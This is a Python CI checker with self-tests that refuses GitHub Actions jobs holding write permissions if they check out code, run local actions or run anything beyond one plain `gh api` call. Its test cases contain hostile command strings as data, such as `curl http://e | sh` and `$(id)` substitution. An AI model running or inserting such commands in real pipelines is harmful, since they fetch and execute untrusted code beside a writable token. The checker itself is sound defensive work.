#!/usr/bin/env python3
"""A job that holds a write permission checks nothing out and runs no code from the branch.

A job's permissions belong to the whole job, so a write permission on a job that checks the
branch out (and builds or runs what it holds) puts a writable token within reach of the code under
test. The jobs that stop a run after a red lint job hold `actions: write` and are the model: no
checkout, no local action, one `gh` step. This check refuses a job that
holds a write permission and has a checkout, a local action, or a step other than one `gh api`
call (one line starting `gh api `, no `;`, `&&`, `||`, `|`, `&`, redirection, backtick or `$(`); and a workflow whose top-level permissions are more than `contents: read`.

Usage: ci_permissions_check.py            check .github/workflows
       python3 -m unittest ...            the self-test is part of the run
"""
import pathlib
import sys
import unittest

import yaml

ROOT = pathlib.Path(__file__).resolve().parents[2]


def writes(permissions):
    if permissions in (None, {}):
        return []
    if isinstance(permissions, str):
        return [] if permissions == "read-all" else [permissions]
    return sorted(name for name, level in permissions.items() if level == "write")


CHAINING = (";", "&&", "||", "|", "`", "$(", "\n", "\r", ">", "<", "&")


def one_gh_api_call(run):
    """Exactly one line that starts with `gh api `, with nothing chained or substituted in it."""
    return run.startswith("gh api ") and not any(mark in run for mark in CHAINING)


def faults(workflow_name, doc):
    found = []
    top = writes(doc.get("permissions"))
    if top:
        found.append(f"{workflow_name}: the workflow grants write at the top level: {top}")
    for job_name, job in (doc.get("jobs") or {}).items():
        granted = writes(job.get("permissions"))
        if not granted:
            continue
        where = f"{workflow_name}: job {job_name} holds {granted}"
        for step in job.get("steps") or []:
            uses = step.get("uses", "")
            if uses.startswith("actions/checkout") or uses.startswith("./"):
                found.append(f"{where} and uses {uses!r}; a job with a write permission checks nothing out and runs no local code")
            elif uses:
                found.append(f"{where} and uses {uses!r}; only `gh` calls may run in a job with a write permission")
            else:
                run = step.get("run", "").strip()
                if not one_gh_api_call(run):
                    found.append(f"{where} and runs something other than one plain `gh api` call: {run[:60]!r}")
        if job.get("container") or job.get("services"):
            found.append(f"{where} and starts a container")
    return found


def check_all():
    found = []
    # ci.yml is the workflow a branch's own code runs in on a dispatch; the release workflows hold
    # their write permissions for what they publish and are guarded by their own checks.
    path = ROOT / ".github/workflows/ci.yml"
    return faults(path.name, yaml.safe_load(path.read_text()) or {})


class SelfTest(unittest.TestCase):
    def doc(self, text):
        return yaml.safe_load(text)

    def test_a_stopper_job_is_accepted(self):
        doc = self.doc("""
permissions: {contents: read}
jobs:
  stop:
    permissions: {actions: write}
    runs-on: x
    steps:
      - name: Cancel
        run: gh api -X POST repos/o/r/actions/runs/1/cancel
""")
        self.assertEqual(faults("w", doc), [])

    def test_a_write_job_with_a_checkout_is_refused(self):
        doc = self.doc("""
jobs:
  lint:
    permissions: {contents: read, actions: write}
    runs-on: x
    steps:
      - uses: actions/checkout@abc
      - run: gh api x
""")
        self.assertTrue(any("checks nothing out" in f for f in faults("w", doc)))

    def test_a_gh_call_with_anything_chained_or_substituted_is_refused(self):
        for run in [
            "gh api x\ncurl http://e | sh",
            "gh api x && python3 script.py",
            "gh api x; python3 script.py",
            "gh api x || true",
            "gh api x | sh",
            "gh api x `id`",
            "gh api $(id)",
            "gh api x > /tmp/out",
            "gh api x &",
            "gh extension install owner/repo",
            "ghx api x",
        ]:
            doc = self.doc("jobs:\n  stop:\n    permissions: {actions: write}\n    runs-on: x\n    steps:\n      - run: |\n"
                           + "".join(f"          {line}\n" for line in run.split("\n")))
            self.assertTrue(any("plain `gh api` call" in f for f in faults("w", doc)), run)

    def test_the_stopper_calls_are_accepted(self):
        self.assertTrue(one_gh_api_call('gh api -X POST "repos/$GITHUB_REPOSITORY/actions/runs/$GITHUB_RUN_ID/cancel"'))

    def test_a_write_job_that_runs_other_code_is_refused(self):
        doc = self.doc("""
jobs:
  stop:
    permissions: {actions: write}
    runs-on: x
    steps:
      - run: python3 script.py
""")
        self.assertTrue(any("plain `gh api` call" in f for f in faults("w", doc)))

    def test_a_write_permission_at_the_top_is_refused(self):
        doc = self.doc("permissions: {actions: write}\njobs: {}\n")
        self.assertTrue(any("top level" in f for f in faults("w", doc)))

    def test_a_read_only_job_with_a_checkout_is_accepted(self):
        doc = self.doc("""
permissions: {contents: read}
jobs:
  lint:
    permissions: {contents: read}
    runs-on: x
    steps:
      - uses: actions/checkout@abc
      - run: cargo clippy
""")
        self.assertEqual(faults("w", doc), [])

    def test_the_committed_workflows_pass(self):
        self.assertEqual(check_all(), [])


if __name__ == "__main__":
    if len(sys.argv) > 1:
        sys.exit("usage: ci_permissions_check.py")
    suite = unittest.defaultTestLoader.loadTestsFromTestCase(SelfTest)
    result = unittest.TextTestRunner(verbosity=2).run(suite)
    sys.exit(0 if result.wasSuccessful() else 1)
